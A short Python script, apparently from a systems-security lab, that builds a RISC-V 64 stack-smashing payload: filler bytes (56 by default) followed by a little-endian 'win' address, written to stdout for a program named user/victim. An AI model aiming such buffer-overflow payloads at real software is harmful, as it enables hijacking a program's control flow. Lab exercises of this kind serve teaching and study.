#!/usr/bin/env python3
"""Build stack-smash payload for user/victim (RISC-V 64, little-endian)."""
import struct
import sys


def main():
    if len(sys.argv) < 2:
        print("usage: gen-payload.py WIN_ADDR [offset]", file=sys.stderr)
        sys.exit(1)
    win = int(sys.argv[1], 0)
    offset = int(sys.argv[2], 0) if len(sys.argv) > 2 else 56
    sys.stdout.buffer.write(b"X" * offset + struct.pack("<Q", win))


if __name__ == "__main__":
    main()
